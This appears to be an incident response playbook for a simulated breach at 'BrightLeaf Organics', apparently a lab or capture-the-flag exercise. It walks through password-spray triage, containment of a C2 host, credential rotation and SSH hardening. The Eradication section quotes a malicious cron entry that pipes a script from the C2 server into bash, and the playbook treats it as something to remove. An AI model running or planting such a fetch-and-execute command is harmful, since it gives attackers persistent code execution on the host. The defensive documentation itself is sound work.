# Incident Response Playbook — Operation DarkLeaf

> **Scope**: Specific, actionable response procedures for the BrightLeaf Organics incident (`appserver01`, internal hosts `10.10.0.12` / `10.10.0.20`, and external C2 `45.77.201.9` / `update.darkleaf-c2.net`). Sensitive recovered credentials and challenge flags are intentionally excluded.

## 1. Preparation
- Maintain centralized, tamper-evident syslog forwarding (`/var/log/auth.log`) and full-packet network capture retention.
- Enforce SSH public-key authentication (`PasswordAuthentication no`) and disable legacy plaintext protocols such as FTP (`port 21`).
- Maintain offline forensic acquisition tooling and pre-validated SHA-256 verification procedures.

## 2. Identification
- **Triage Password Spray Alerts**: Correlate `sshd` `Failed password` bursts across multiple usernames from external IPs (e.g., `45.77.201.9` in `evidence_auth.log` Lines `#7–#16`).
- **Verify Compromised Account**: Check for subsequent `Accepted password` events from the spray source (`backup_svc` at Line `#17`, `Dec 01 02:41:22`).
- **Inspect Privilege Escalation & Cron**: Audit `sudo` transitions to `root` (Lines `#18–#19`) and `CRON` executions (`Line #20`).
- **Preserve Evidence**: Acquire read-only forensic copies of `auth.log`, PCAPs, and disk images; verify SHA-256 hashes before analysis.

## 3. Containment
- **Block Confirmed Malicious Indicators**: Block external C2 IP `45.77.201.9` at perimeter firewalls and sinkhole `update.darkleaf-c2.net` at internal DNS.
- **Isolate Affected Hosts**: Quarantine `appserver01` and internal host `10.10.0.12` (observed beaconing in `evidence_network.pcap` Packets `#33–#62`) from unrestricted egress.
- **Disable Compromised Account**: Lock/disable `backup_svc` (`usermod -L backup_svc`) and terminate active `pts/1` sessions.
- **Review Lateral Exposure**: Audit `10.10.0.20` (scanned on ports `21, 22, 445`) and `10.10.0.50` for unauthorized access.

## 4. Eradication
- **Remove Malicious Persistence (Post-Preservation)**: After forensic imaging is complete, inspect and remove the malicious `root` crontab entry (`curl -s http://45.77.201.9/gate.php | bash`).
- **Credential Rotation**: Rotate all credentials associated with `backup_svc` (both SSH and FTP), as well as any secrets/keys potentially accessible on `appserver01` or the shared drive (`customers.csv`, `payroll_2026.xlsx`, `vpn_keys.zip` listed in `?TAGING.TXT`).
- **Privilege & Sudo Review**: Audit `/etc/sudoers` and `/etc/sudoers.d/` to revoke unrestricted `NOPASSWD` or shell/crontab access for service accounts.
- **SSH Access Review**: Audit `~/.ssh/authorized_keys` across all accounts for unauthorized keys added during root access.

## 5. Recovery
- **Harden & Restore Services**: Re-enable services only after confirming clean system state, disabling password-based SSH, and migrating FTP (`port 21`) to SFTP.
- **Validation**: Verify no outbound beacons to `45.77.201.9` or `update.darkleaf-c2.net` recur, and confirm `CRON` logs contain only authorized jobs.
- **Enhanced Monitoring**: Deploy `detection/darkleaf_password_spray.yml` to the SIEM and monitor for repeated authentication failures.

## 6. Lessons Learned
- **Communication & Documentation**: Deliver executive summary, timeline, and risk register to management; document root cause (plaintext FTP exposure + password-enabled SSH + permissive `sudo`).
- **Control Improvements**: Implement MFA/key-only SSH, network segmentation between internal tiers, and egress filtering to prevent unauthenticated HTTP C2 beaconing.
